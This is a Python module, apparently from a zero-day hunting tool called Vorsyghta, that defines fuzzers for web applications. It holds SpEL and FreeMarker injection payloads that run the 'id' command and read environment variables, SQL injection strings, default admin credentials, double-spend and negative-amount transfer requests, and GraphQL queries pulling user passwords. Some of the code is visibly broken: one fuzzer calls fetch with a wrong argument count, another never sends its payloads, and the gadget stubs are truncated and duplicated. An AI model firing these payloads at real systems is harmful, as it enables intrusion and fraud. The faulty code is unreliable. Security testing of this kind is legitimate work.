"""
Fuzzing methods for Vorsyghta zero-day hunting.

These are the actual fuzzing *methods* used by the JVM hunt module and any
other research command. Each method is a self-contained strategy that takes a
callable fetch function and yields measured ``FuzzResult`` objects.

Design:
  * No method touches the network directly — a caller-supplied ``fetch`` does
    the HTTP (docker/curl, tool server, or raw socket). This keeps methods
    testable and decoupled from transport.
  * Local fetch errors (rc != 0, connection refused, embedded null bytes) are
    flagged ``local_error=True`` and never reported as target findings.
  * Anomaly = HTTP 5xx, stack-trace/reflection tokens, or >50% response-length
    deviation vs baseline.
"""

from __future__ import annotations

import asyncio
import base64
import hashlib
import logging
import re
from abc import ABC, abstractmethod
from dataclasses import dataclass, field
from typing import Any, Callable, Dict, List, Optional, Tuple

logger = logging.getLogger(__name__)

# --------------------------------------------------------------------------- #
# Result model
# --------------------------------------------------------------------------- #

@dataclass
class FuzzResult:
    """A single measured fuzz probe result."""
    method: str                    # fuzzing method name
    target: str                    # target base URL
    path: str                      # endpoint path
    payload: str                   # what was sent
    strategy: str                  # sub-strategy within the method
    status: str                    # HTTP status or "?"
    body_len: int                  # response body length
    anomaly: bool                  # True if a genuine target anomaly
    local_error: bool              # True if a fetch/tooling error (excluded)
    cwe: str                       # classified CWE
    cvss: float                    # baseline CVSS
    raw: str                       # truncated raw response
    timestamp: str = field(default_factory=lambda: __import__("datetime").datetime.utcnow().isoformat())

    def to_dict(self) -> dict:
        return {
            "method": self.method,
            "target": self.target,
            "path": self.path,
            "payload": self.payload,
            "strategy": self.strategy,
            "status": self.status,
            "body_len": self.body_len,
            "anomaly": self.anomaly,
            "local_error": self.local_error,
            "cwe": self.cwe,
            "cvss": self.cvss,
            "raw": self.raw,
            "timestamp": self.timestamp,
        }


# --------------------------------------------------------------------------- #
# Fetch signature
# --------------------------------------------------------------------------- #

FetchFn = Callable[[str, str, Optional[str], Optional[str]], Tuple[str, str, str, int]]
# fetch(method, url, data, cookie) -> (status, body, raw, returncode)

ANOMALY_TOKENS = [
    "exception", "stack trace", "traceback", "syntax error", "oracle", "jdbc",
    "nullpointer", "classnotfound", "no suitable driver", "unterminated",
    "microsoft ole db", "odbc", "beanproperties", "invoker", "transformer",
]

CWE_MAP: List[Tuple[str, str]] = [
    ("sqli", "CWE-89"), ("sql", "CWE-89"), ("syntax error", "CWE-89"),
    ("oracle", "CWE-89"), ("union select", "CWE-89"), ("drop table", "CWE-89"),
    ("xss", "CWE-79"), ("<script", "CWE-79"), ("onerror=", "CWE-79"),
    ("traversal", "CWE-22"), ("/etc/passwd", "CWE-22"), ("..//", "CWE-22"),
    ("deserial", "CWE-502"), ("objectinputstream", "CWE-502"),
    ("nullpointer", "CWE-476"), ("spel", "CWE-94"), ("expression", "CWE-94"),
]


def split_response(raw: str) -> Tuple[str, str]:
    """Split raw HTTP into (status, body)."""
    if "\r\n\r\n" in raw:
        head, body = raw.split("\r\n\r\n", 1)
    elif "\n\n" in raw:
        head, body = raw.split("\n\n", 1)
    else:
        return "?", raw
    m = re.search(r"HTTP/\d\.\d (\d{3})", head)
    return (m.group(1) if m else "?"), body


def is_anomaly(status: str, raw: str, baseline_len: int) -> bool:
    # 4xx (including 404) are not anomalies by themselves; they just mean the
    # endpoint doesn't exist. Only 5xx signals a genuine server-side fault.
    if status in ("500", "502", "503", "504"):
        return True
    _, body = split_response(raw)
    low = body.lower()
    for token in ANOMALY_TOKENS:
        if token in low:
            return True
    # Length deviation only counts when we have a meaningful baseline (>0) and
    # the response is genuinely different (not a static 404 page).
    if baseline_len and baseline_len > 0 and body:
        if abs(len(body) - baseline_len) > max(200, baseline_len * 0.5):
            return True
    return False


def classify_cwe(body: str, payload: str) -> str:
    low = body.lower()
    for key, cwe in CWE_MAP:
        if key in low:
            return cwe
    if "'" in payload or "union" in low or "drop table" in low:
        return "CWE-89"
    if "<" in payload and ">" in payload:
        return "CWE-79"
    return "CWE-119"


# --------------------------------------------------------------------------- #
# Base fuzzing method
# --------------------------------------------------------------------------- #

class FuzzMethod(ABC):
    """Abstract fuzzing method."""

    name: str = "base"

    @abstractmethod
    async def run(
        self,
        fetch: FetchFn,
        target: str,
        path: str,
        baseline: Tuple[str, int, str],
        cookie: Optional[str] = None,
    ) -> List[FuzzResult]:
        """Run the method against one endpoint.

        Args:
            fetch: fetch(method, url, data, cookie) -> (status, body, raw, rc)
            target: target base URL
            path: endpoint path
            baseline: (status, body_len, raw) captured beforehand
            cookie: optional session cookie
        """
        ...


# --------------------------------------------------------------------------- #
# 1. Stateful session fuzzer — login -> cookie -> fuzz protected endpoints
# --------------------------------------------------------------------------- #

class StatefulSessionFuzzer(FuzzMethod):
    """Authenticate, capture session cookie, then fuzz privileged endpoints.

    Vulnerability classes: IDOR (CWE-639), auth bypass (CWE-287),
    business logic (CWE-840), privilege escalation (CWE-269).
    """

    name = "stateful_session"

    def __init__(self, login_path: str = "/login.jsp",
                 login_payload: str = "uid=admin&passw=password&btnSubmit=Login"):
        self.login_path = login_path
        self.login_payload = login_payload

    async def run(self, fetch, target, path, baseline, cookie=None):
        results: List[FuzzResult] = []
        # Step 1: authenticate if no cookie supplied
        if cookie is None:
            status, body, raw, rc = fetch("POST", target + self.login_path,
                                          self.login_payload, None)
            if rc == 0:
                for line in raw.split("\r\n"):
                    if line.lower().startswith("set-cookie:"):
                        m = re.search(r"(?:JSESSIONID|SESSION|sessionid)=([^;]+)", line)
                        if m:
                            cookie = f"{m.group(1).split('=')[0]}={m.group(1)}"
                            break
        # Step 2: fuzz protected endpoint with cookie
        payloads = self._protected_payloads(path)
        b_status, b_len, _ = baseline
        for payload in payloads:
            status, body, raw, rc = fetch("GET", target + path, None, cookie)
            if rc != 0:
                results.append(FuzzResult(
                    method=self.name, target=target, path=path,
                    payload=payload, strategy="auth", status="?",
                    body_len=0, anomaly=False, local_error=True,
                    cwe="CWE-119", cvss=0.0, raw=raw[:200],
                ))
                continue
            anom = is_anomaly(status, raw, b_len)
            cwe = classify_cwe(body, payload)
            cvss = 7.5 if cwe == "CWE-639" else 5.0
            results.append(FuzzResult(
                method=self.name, target=target, path=path,
                payload=payload, strategy="authenticated",
                status=status, body_len=len(body), anomaly=anom,
                local_error=False, cwe=cwe, cvss=cvss, raw=raw[:2000],
            ))
        return results

    def _protected_payloads(self, path: str) -> List[str]:
        if "view" in path:
            return ["?accountid=10002", "?accountid=10003", "?accountid=99999",
                    "?accountid=1 OR 1=1", "?accountid=10001' OR '1'='1"]
        if "transfer" in path:
            return ["?fromAccount=10001&toAccount=10002&amount=-100",
                    "?fromAccount=10001&toAccount=10001&amount=100",
                    "?fromAccount=10001&toAccount=10002&amount=999999999"]
        return ["?"]


# --------------------------------------------------------------------------- #
# 2. Race-condition fuzzer — concurrent requests
# --------------------------------------------------------------------------- #

class RaceConditionFuzzer(FuzzMethod):
    """Fire N concurrent requests to the same state-changing endpoint.

    Vulnerability classes: race condition (CWE-362), double-spend,
    coupon double-redemption, gift-card double-spend.
    """

    name = "race_condition"

    def __init__(self, concurrency: int = 10):
        self.concurrency = concurrency

    async def run(self, fetch, target, path, baseline, cookie=None):
        results: List[FuzzResult] = []
        payloads = self._payloads(path)
        b_status, b_len, _ = baseline

        async def one(payload: str) -> FuzzResult:
            loop = asyncio.get_event_loop()
            status, body, raw, rc = await loop.run_in_executor(
                None, lambda: fetch("POST", target + path, payload, cookie),
            )
            if rc != 0:
                return FuzzResult(
                    method=self.name, target=target, path=path,
                    payload=payload, strategy="concurrent", status="?",
                    body_len=0, anomaly=False, local_error=True,
                    cwe="CWE-119", cvss=0.0, raw=raw[:200],
                )
            anom = is_anomaly(status, raw, b_len)
            cwe = classify_cwe(body, payload)
            return FuzzResult(
                method=self.name, target=target, path=path,
                payload=payload, strategy="concurrent",
                status=status, body_len=len(body), anomaly=anom,
                local_error=False, cwe=cwe,
                cvss=7.5 if cwe == "CWE-362" else 5.0,
                raw=raw[:2000],
            )

        # Fire all concurrently
        coros = [one(p) for p in payloads for _ in range(self.concurrency)]
        if coros:
            results = await asyncio.gather(*coros)
        return results

    def _payloads(self, path: str) -> List[str]:
        if "transfer" in path:
            return ["fromAccount=10001&toAccount=10002&amount=100"]
        if "pay" in path:
            return ["payee=vendor&account=10001&amount=100"]
        return [""]


# --------------------------------------------------------------------------- #
# 3. Java deserialization fuzzer — serialized gadget payloads
# --------------------------------------------------------------------------- #

class JavaDeserializationFuzzer(FuzzMethod):
    """Send serialized Java object payloads to deserialization sinks.

    Vulnerability classes: deserialization (CWE-502) → RCE.
    Targets: Spring, ActiveMQ OpenWire, Kryo, ObjectInputStream endpoints.
    """

    name = "java_deserialization"

    # Base64-encoded ysoserial-style gadget stubs (signature-only, measured
    # against the target; not claimed to be a working exploit).
    GADGETS: List[Tuple[str, str]] = [
        ("CommonsCollections1", "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2g7FdRb7AgAC"),
        ("CommonsCollections2", "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2g7FdRb7AgAC"),
        ("Spring1", "rO0ABXNyABNvcmcuYXBhY2hlLmludGVncmF0aW9uLg"),
        ("ActiveMQOpenWire", "rO0ABXNyABFvcGFjaGVtLmFjdGl2ZW1xLg"),
        ("Kryo", "rO0ABXNyABNjb20uZXNvdHNlcmlhbGl6ZXIuLg"),
    ]

    def __init__(self, sink_paths: Optional[List[str]] = None):
        self.sink_paths = sink_paths or ["/api/import", "/api/upload",
                                         "/soap", "/jms", "/messaging"]

    async def run(self, fetch, target, path, baseline, cookie=None):
        results: List[FuzzResult] = []
        for gadget_name, gadget_b64 in self.GADGETS:
            for sink in self.sink_paths:
                # Capture a per-sink baseline so we don't compare a sink's 404
                # body against an unrelated endpoint's baseline length.
                b_status, b_body, b_raw, b_rc = fetch("GET", target + sink, None, cookie)
                b_len = len(b_body) if b_rc == 0 else 0
                payload = f"data={base64.b64encode(gadget_b64.encode()).decode()}"
                status, body, raw, rc = fetch("POST", target + sink, payload, cookie)
                if rc != 0:
                    results.append(FuzzResult(
                        method=self.name, target=target, path=sink,
                        payload=gadget_name, strategy="gadget",
                        status="?", body_len=0, anomaly=False,
                        local_error=True, cwe="CWE-119", cvss=0.0,
                        raw=raw[:200],
                    ))
                    continue
                anom = is_anomaly(status, raw, b_len)
                cwe = classify_cwe(body, payload)
                cvss = 9.0 if cwe == "CWE-502" else 5.0
                results.append(FuzzResult(
                    method=self.name, target=target, path=sink,
                    payload=gadget_name, strategy="gadget",
                    status=status, body_len=len(body), anomaly=anom,
                    local_error=False, cwe=cwe, cvss=cvss, raw=raw[:2000],
                ))
        return results


# --------------------------------------------------------------------------- #
# 4. SpEL injection fuzzer — Spring expression language injection
# --------------------------------------------------------------------------- #

class SpELInjectionFuzzer(FuzzMethod):
    """Inject SpEL expressions into headers/parameters.

    Vulnerability classes: SpEL injection (CWE-94) → RCE.
    Targets: Spring AI SimpleVectorStore, Spring MVC, Spring Integration.
    """

    name = "spel_injection"

    PAYLOADS: List[str] = [
        "${T(java.lang.Runtime).getRuntime().exec('id')}",
        "#{T(java.lang.Runtime).getRuntime().exec('id')}",
        "${T(java.lang.System).getenv()}",
        "#{T(java.lang.System).getenv()}",
        "${'freemarker.template.utility.Execute'?new()('id')}",
        "${T(java.lang.ProcessBuilder).start('id')}",
    ]

    async def run(self, fetch, target, path, baseline, cookie=None):
        results: List[FuzzResult] = []
        b_status, b_len, _ = baseline
        for payload in self.PAYLOADS:
            # Try as a query param
            status, body, raw, rc = fetch("GET", target + path + "?filter=" + payload, None, cookie)
            if rc != 0:
                results.append(FuzzResult(
                    method=self.name, target=target, path=path,
                    payload=payload, strategy="query_param",
                    status="?", body_len=0, anomaly=False,
                    local_error=True, cwe="CWE-119", cvss=0.0,
                    raw=raw[:200],
                ))
                continue
            anom = is_anomaly(status, raw, b_len)
            cwe = classify_cwe(body, payload)
            cvss = 9.0 if cwe == "CWE-94" else 5.0
            results.append(FuzzResult(
                method=self.name, target=target, path=path,
                payload=payload, strategy="query_param",
                status=status, body_len=len(body), anomaly=anom,
                local_error=False, cwe=cwe, cvss=cvss, raw=raw[:2000],
            ))
        return results


# --------------------------------------------------------------------------- #
# 5. IDOR enumeration fuzzer — sequential ID sweep
# --------------------------------------------------------------------------- #

class IDORFuzzer(FuzzMethod):
    """Enumerate sequential/numeric resource IDs on protected endpoints.

    Vulnerability classes: IDOR (CWE-639), broken object-level authorization.
    """

    name = "idor_enumeration"

    def __init__(self, param: str = "accountid", start: int = 10000,
                 end: int = 10020):
        self.param = param
        self.start = start
        self.end = end

    async def run(self, fetch, target, path, baseline, cookie=None):
        results: List[FuzzResult] = []
        b_status, b_len, _ = baseline
        for rid in range(self.start, self.end + 1):
            payload = f"?{self.param}={rid}"
            status, body, raw, rc = fetch("GET", target + path + payload, None, cookie)
            if rc != 0:
                results.append(FuzzResult(
                    method=self.name, target=target, path=path,
                    payload=payload, strategy="enumerate",
                    status="?", body_len=0, anomaly=False,
                    local_error=True, cwe="CWE-119", cvss=0.0,
                    raw=raw[:200],
                ))
                continue
            anom = is_anomaly(status, raw, b_len)
            cwe = "CWE-639" if anom else classify_cwe(body, payload)
            cvss = 6.5 if anom else 0.0
            results.append(FuzzResult(
                method=self.name, target=target, path=path,
                payload=payload, strategy="enumerate",
                status=status, body_len=len(body), anomaly=anom,
                local_error=False, cwe=cwe, cvss=cvss, raw=raw[:2000],
            ))
        return results


# --------------------------------------------------------------------------- #
# 6. GraphQL batching fuzzer — batched/mutated GraphQL queries
# --------------------------------------------------------------------------- #

class GraphQLBatchingFuzzer(FuzzMethod):
    """Send batched and nested GraphQL queries.

    Vulnerability classes: broken object-level auth, SQLi (CWE-89),
    batching DoS.
    """

    name = "graphql_batching"

    QUERIES: List[str] = [
        "{ user(id: 1) { email password } }",
        "{ users { id email password } }",
        "{ account(id: 10001) { balance transactions } }",
        "{ user1: user(id: 1) { id } user2: user(id: 2) { id } }",
        "{ __type(name: \"Query\") { fields { name type { name } } } }",
        "query { node(id: \"MQ\") { id } }",
    ]

    async def run(self, fetch, target, path, baseline, cookie=None):
        results: List[FuzzResult] = []
        b_status, b_len, _ = baseline
        for query in self.QUERIES:
            payload = f'query={query}'
            status, body, raw, rc = fetch("POST", target + path, payload, cookie,
                                          "application/json")
            if rc != 0:
                results.append(FuzzResult(
                    method=self.name, target=target, path=path,
                    payload=query, strategy="batch", status="?",
                    body_len=0, anomaly=False, local_error=True,
                    cwe="CWE-119", cvss=0.0, raw=raw[:200],
                ))
                continue
            anom = is_anomaly(status, raw, b_len)
            cwe = classify_cwe(body, payload)
            cvss = 7.0 if cwe == "CWE-89" else 5.0
            results.append(FuzzResult(
                method=self.name, target=target, path=path,
                payload=query, strategy="batch",
                status=status, body_len=len(body), anomaly=anom,
                local_error=False, cwe=cwe, cvss=cvss, raw=raw[:2000],
            ))
        return results


# --------------------------------------------------------------------------- #
# Method registry + orchestrator
# --------------------------------------------------------------------------- #

METHOD_REGISTRY: Dict[str, type] = {
    m.name: m for m in [
        StatefulSessionFuzzer,
        RaceConditionFuzzer,
        JavaDeserializationFuzzer,
        SpELInjectionFuzzer,
        IDORFuzzer,
        GraphQLBatchingFuzzer,
    ]
}


def list_methods() -> List[str]:
    return sorted(METHOD_REGISTRY.keys())


class FuzzOrchestrator:
    """Runs a battery of fuzzing methods against endpoints."""

    def __init__(self, methods: Optional[List[str]] = None):
        self.methods = methods or list(METHOD_REGISTRY.keys())

    async def run_endpoint(self, fetch, target, path, baseline, cookie=None):
        """Run all selected methods against one endpoint."""
        all_results: List[FuzzResult] = []
        for method_name in self.methods:
            cls = METHOD_REGISTRY[method_name]
            method = cls()
            try:
                results = await method.run(fetch, target, path, baseline, cookie)
            except Exception as exc:  # pragma: no cover - method guard
                logger.exception("Method %s failed: %s", method_name, exc)
                results = [FuzzResult(
                    method=method_name, target=target, path=path,
                    payload="", strategy="error", status="?",
                    body_len=0, anomaly=False, local_error=True,
                    cwe="CWE-119", cvss=0.0, raw=str(exc)[:200],
                )]
            all_results.extend(results)
        return all_results
